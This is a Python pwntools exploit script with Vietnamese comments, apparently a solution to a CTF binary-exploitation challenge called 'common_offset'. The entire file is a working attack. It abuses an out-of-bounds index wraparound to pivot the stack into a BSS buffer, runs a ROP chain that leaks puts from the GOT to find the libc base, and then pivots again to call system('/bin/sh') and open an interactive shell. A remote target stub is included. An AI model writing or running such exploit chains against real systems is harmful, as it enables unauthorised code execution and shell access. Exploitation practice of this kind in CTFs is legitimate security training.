from pwn import *

context.arch = 'amd64'
context.os = 'linux'
# context.log_level = 'debug'

BINARY = './common_offset'
LIBC = './libc.so.6'

elf = ELF(BINARY)
libc = ELF(LIBC)
rop = ROP(elf)

# Tìm các Gadget cần thiết trong file thực thi
pop_rdi = rop.find_gadget(['pop rdi', 'ret'])[0]
leave_ret = rop.find_gadget(['leave', 'ret'])[0]
start_addr = elf.sym['_start']

# Địa chỉ mảng buffers trên BSS (từ kết quả GDB của bạn)
buffers_0 = 0x4040a0

def exploit():
    p = process(BINARY)
    # p = remote('IP_SERVER', 1089)

    # ========================================================
    # STAGE 1: LEAK LIBC & RESTART PROGRAM
    # ========================================================
    p.sendafter(b"Put your name:\n> ", b"admin\n")

    # VÒNG 1: Viết ROP Chain (Leak) vào buffers[0] + 1
    p.sendlineafter(b"Choose the index:\n> ", b"0")
    p.sendlineafter(b"Increase the offset:\n> ", b"1")
    
    # Tạo ROP Chain dài đúng 30 bytes (giới hạn của fgets)
    # Không dùng dấu \n để tránh làm bẩn địa chỉ _start
    rop_leak = p64(pop_rdi) + p64(elf.got['puts']) + p64(elf.plt['puts']) + p64(start_addr)[:6]
    rop_leak = rop_leak.ljust(30, b"\x00")
    p.sendafter(b"Write on the file:\n> ", rop_leak)

    # VÒNG 2: OOB Write (Index = 4) -> Kích hoạt Stack Pivot
    p.sendlineafter(b"Choose the index:\n> ", b"3")  # Đệm index
    p.sendlineafter(b"Increase the offset:\n> ", b"255") # Tràn số -> Index 4, Offset 0

    # Tính toán Fake RBP để khi leave; ret, RSP sẽ trỏ đúng vào buffers[0] + 1
    fake_rbp = buffers_0 + 1 - 8 
    pivot_payload = b"A"*7 + p64(fake_rbp) + p64(leave_ret) + b"\n"
    p.sendafter(b"Write on the file:\n> ", pivot_payload)

    # Hứng địa chỉ Libc bị leak
    p.recvuntil(b"Goodbye, admin!\n")
    leak = u64(p.recvline().strip().ljust(8, b"\x00"))
    libc.address = leak - libc.sym['puts']
    log.success(f"[+] LIBC LEAKED: {hex(libc.address)}")

    # ========================================================
    # STAGE 2: GET SHELL (Chương trình đã khởi động lại ở _start)
    # ========================================================
    p.sendafter(b"Put your name:\n> ", b"pwned\n")

    # VÒNG 1: Viết ROP Chain (Shell) đè lên buffers cũ
    p.sendlineafter(b"Choose the index:\n> ", b"0")
    p.sendlineafter(b"Increase the offset:\n> ", b"1")

    ret = rop.find_gadget(['ret'])[0] # Cần gadget này để Align Stack (16-bytes cho system)
    binsh = next(libc.search(b"/bin/sh"))
    system = libc.sym['system']

    # Tạo ROP Shell dài đúng 30 bytes
    rop_shell = p64(ret) + p64(pop_rdi) + p64(binsh) + p64(system)[:6]
    rop_shell = rop_shell.ljust(30, b"\x00")
    p.sendafter(b"Write on the file:\n> ", rop_shell)

    # VÒNG 2: Stack Pivot lần 2 để lấy Shell
    p.sendlineafter(b"Choose the index:\n> ", b"3")
    p.sendlineafter(b"Increase the offset:\n> ", b"255")
    p.sendafter(b"Write on the file:\n> ", pivot_payload)

    log.success("[+] ĐANG BẬT SHELL...")
    p.interactive()

if __name__ == "__main__":
    exploit()